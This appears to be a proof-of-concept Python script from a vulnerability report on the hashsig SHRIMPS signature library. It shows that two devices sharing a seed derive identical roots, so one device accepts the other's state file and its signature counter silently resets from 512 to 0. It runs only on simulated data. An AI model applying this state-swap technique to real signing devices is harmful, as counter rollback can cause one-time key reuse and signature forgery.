#!/usr/bin/env python3
"""Clean-room reproduction of andrepatta/hashsig (da711b11) SHRIMPS cross-device
state-file swap bypassing loadOrInit root validation.

Mirrors:
- go/shrimps/shrimps.go: deriveMaterial (L256-263), combinedRoot (L384-392),
  loadOrInit (L414-435), persistState (L437-447)
- go/state/filestate/filestate.go: Read/WriteFile CRC32-IEEE trailer
"""
import hashlib, os, struct, tempfile, zlib

STATE_LEN = 32

def sig_hash_16(data: bytes) -> bytes:
    return hashlib.sha256(data).digest()[:16]

def hash256(data: bytes) -> bytes:
    return hashlib.sha256(hashlib.sha256(data).digest()).digest()

def derive_material(seed: bytes) -> tuple[bytes, bytes, bytes, bytes, bytes]:
    # Exact domain strings from go/shrimps/shrimps.go L256-263 (independent of DeviceID)
    pk_seed = sig_hash_16(seed + b"hashsig-shrimps-pkseed")
    sk_c = sig_hash_16(seed + b"hashsig-shrimps-compact-seed")
    sk_f = sig_hash_16(seed + b"hashsig-shrimps-fallback-seed")
    sk_prf_c = sig_hash_16(seed + b"hashsig-shrimps-compact-prf")
    sk_prf_f = sig_hash_16(seed + b"hashsig-shrimps-fallback-prf")
    return pk_seed, sk_c, sk_f, sk_prf_c, sk_prf_f

def combined_root(c_root: bytes, f_root: bytes) -> bytes:
    return hash256(c_root + f_root)[:16]

def persist_state(path: str, dev_ctr: int, fb_ctr: int, comb_root: bytes) -> None:
    body = struct.pack(">QQ", dev_ctr, fb_ctr) + comb_root
    assert len(body) == STATE_LEN
    crc = struct.pack(">I", zlib.crc32(body) & 0xFFFFFFFF)
    with open(path, "wb") as f:
        f.write(body + crc)

def load_or_init(path: str, expected_comb_root: bytes) -> tuple[int, int]:
    data = open(path, "rb").read()
    body, want = data[:-4], struct.unpack(">I", data[-4:])[0]
    assert (zlib.crc32(body) & 0xFFFFFFFF) == want, "CRC mismatch"
    assert len(body) == STATE_LEN, "ErrStateCorrupted (length)"
    dev_ctr, fb_ctr = struct.unpack(">QQ", body[:16])
    cached_root = body[16:32]
    assert cached_root == expected_comb_root, "ErrStateCorrupted (root mismatch)"
    return dev_ctr, fb_ctr

def main() -> None:
    seed = bytes([0x42] * 32)
    # Device A ("laptop") and Device B ("phone") share the same wallet seed.
    # Because deriveMaterial(seed) ignores DeviceID, both derive identical key material & roots.
    mat_a = derive_material(seed)
    mat_b = derive_material(seed)
    assert mat_a == mat_b, "Both devices derive identical material from seed"

    # Simulated deterministic compact/fallback roots derived solely from (pk_seed, sk_c, sk_f)
    c_root = sig_hash_16(mat_a[0] + mat_a[1])
    f_root = sig_hash_16(mat_a[0] + mat_a[2])
    root_a = combined_root(c_root, f_root)
    root_b = combined_root(c_root, f_root)
    assert root_a == root_b

    with tempfile.TemporaryDirectory(prefix="shrimps_swap_") as td:
        state_a = os.path.join(td, "laptop.state")
        state_b = os.path.join(td, "phone.state")

        # Device A ("laptop") has exhausted 512 compact signatures; Device B ("phone") is fresh at 0.
        persist_state(state_a, dev_ctr=512, fb_ctr=0, comb_root=root_a)
        persist_state(state_b, dev_ctr=0, fb_ctr=0, comb_root=root_b)

        # Swap: Device A opens Device B's state file through loadOrInit
        loaded_dev_ctr, loaded_fb_ctr = load_or_init(state_b, root_a)
        assert loaded_dev_ctr == 0 and loaded_fb_ctr == 0

        print("PASS: Cross-device state-file swap bypassed loadOrInit root validation:")
        print(f"  - Device A ('laptop') combinedRoot: {root_a.hex()}")
        print(f"  - Device B ('phone')  combinedRoot: {root_b.hex()} (IDENTICAL)")
        print(f"  - Device A expected DeviceCounter=512, silently loaded DeviceCounter={loaded_dev_ctr} from Device B's file")

if __name__ == "__main__":
    main()
